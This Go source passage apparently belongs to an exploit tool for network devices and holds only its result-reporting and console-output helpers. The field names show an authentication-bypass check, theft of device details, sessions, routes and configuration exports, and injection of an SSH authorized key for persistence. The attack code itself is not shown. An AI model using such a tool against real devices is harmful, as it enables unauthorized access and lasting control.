func clip(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

func stripNewlines(s string) string {
	r := strings.NewReplacer("\r", " ", "\n", " ", "\t", " ")
	return strings.TrimSpace(r.Replace(s))
}

func reportPairs(res Result) [][2]string {
	pairs := [][2]string{
		{"target", res.Target},
		{"mode", res.Mode},
		{"status", res.Status},
	}
	add := func(k, v string) {
		if strings.TrimSpace(v) != "" {
			pairs = append(pairs, [2]string{k, stripNewlines(v)})
		}
	}
	if res.Variant != "" {
		add("variant", res.Variant)
	}
	if res.BypassPath != "" {
		add("bypass_path", res.BypassPath)
	}
	if res.BaselineCode > 0 {
		add("baseline_http", strconv.Itoa(res.BaselineCode))
	}
	if res.Model != "" {
		add("model", res.Model)
	}
	if res.Firmware != "" {
		add("firmware", res.Firmware)
	}
	if res.Build != "" && res.Build != res.Firmware {
		add("build", res.Build)
	}
	if res.Hostname != "" {
		add("hostname", res.Hostname)
	}
	if res.SerialNumber != "" {
		add("serial", res.SerialNumber)
	}
	if res.SystemStatusJSON != "" {
		add("system_status", res.SystemStatusJSON)
	}
	if res.Mode == "exploit" && res.Status != "NOT_VULNERABLE" && res.Status != "ERROR" {
		add("ssh_read", strconv.FormatBool(res.SSHRead))
		if res.SSHRead {
			add("ssh_enabled", strconv.FormatBool(res.SSHEnabled))
			add("ssh_allowed_hosts", res.SSHAllowedHosts)
			add("ssh_authorized_keys", strconv.Itoa(res.SSHAuthorizedKeys))
		}
		add("sessions_read", strconv.FormatBool(res.SessionsRead))
		add("routes_read", strconv.FormatBool(res.RoutesRead))
		if res.ExportRequested {
			add("export_file", res.ExportFile)
			add("export_bytes", strconv.Itoa(res.ExportBytes))
		}
		if res.SSHWriteRequested {
			add("ssh_config_written", strconv.FormatBool(res.SSHConfigWritten))
			add("pending_applied", strconv.FormatBool(res.PendingApplied))
			add("ssh_after_enabled", strconv.FormatBool(res.SSHAfterEnabled))
			add("ssh_after_keys", strconv.Itoa(res.SSHAfterKeys))
			add("ssh_key_added", strconv.FormatBool(res.SSHKeyAdded))
		}
	}
	if res.Detail != "" {
		add("detail", res.Detail)
	}
	add("elapsed_ms", strconv.FormatInt(res.ElapsedMs, 10))
	return pairs
}

func writeReportFile(path string, res Result) error {
	var b strings.Builder
	for _, kv := range reportPairs(res) {
		fmt.Fprintf(&b, "%-18s %s\n", kv[0]+":", kv[1])
	}
	return os.WriteFile(path, []byte(b.String()), 0o644)
}

type palette struct {
	reset  string
	red    string
	green  string
	yellow string
	cyan   string
}

func newPalette(enabled bool) palette {
	if !enabled {
		return palette{}
	}
	return palette{
		reset:  "\033[0m",
		red:    "\033[1;31m",
		green:  "\033[1;32m",
		yellow: "\033[1;33m",
		cyan:   "\033[1;36m",
	}
}

func colorEnabled(noColor bool) bool {
	if noColor {
		return false
	}
	return os.Getenv("NO_COLOR") == ""
}

func printBanner(pal palette) {
	fmt.Println()
	fmt.Println(asciiBanner)
	fmt.Println()
	fmt.Printf("%s%s%s\n\n", pal.red, disclaimer, pal.reset)
}

func renderResult(pal palette, res Result) {
	tag := "[-]"
	color := pal.red
	switch res.Status {
	case "VULNERABLE", "EXPLOITED":
		tag = "[+]"
		color = pal.green
	case "PARTIAL":
		tag = "[!]"
		color = pal.yellow
	case "NOT_VULNERABLE":
		tag = "[-]"
		color = pal.red
	default:
		tag = "[-]"
		color = pal.red
	}
	head := fmt.Sprintf("%s%s%s %-22s %s%s%s", color, tag, pal.reset, res.Target, color, res.Status, pal.reset)
	if res.Variant != "" {
		head += "  variant=" + res.Variant
	}
	if res.Firmware != "" {
		head += "  firmware=" + res.Firmware
	}
	if res.Model != "" {
		head += "  model=\"" + res.Model + "\""
	}
	fmt.Println(head)

	if res.BypassPath != "" {
		fmt.Printf("      bypass %s (baseline HTTP %d)\n", res.BypassPath, res.BaselineCode)
	}
	if res.Mode == "exploit" && res.Status != "NOT_VULNERABLE" && res.Status != "ERROR" {
		fmt.Printf("      read: SystemStatus=%v SSH=%v UserSessions=%v Routes=%v\n",
			res.Firmware != "", res.SSHRead, res.SessionsRead, res.RoutesRead)
		if res.SSHRead {
			fmt.Printf("      SSH initial: enabled=%v allowedHosts=[%s] authorizedKeys=%d\n",
				res.SSHEnabled, res.SSHAllowedHosts, res.SSHAuthorizedKeys)
		}
		if res.ExportRequested {
			if res.ExportFile != "" {
				fmt.Printf("      export: %d bytes -> %s\n", res.ExportBytes, res.ExportFile)
			} else {
				fmt.Println("      export: failed")
			}
		}
		if res.SSHWriteRequested {
			fmt.Printf("      write: config=%v apply=%v enabled=%v keys=%d keyAdded=%v\n",
				res.SSHConfigWritten, res.PendingApplied, res.SSHAfterEnabled, res.SSHAfterKeys, res.SSHKeyAdded)
		}
	}
	if res.Detail != "" {
		fmt.Printf("      detail: %s\n", res.Detail)
	}
}
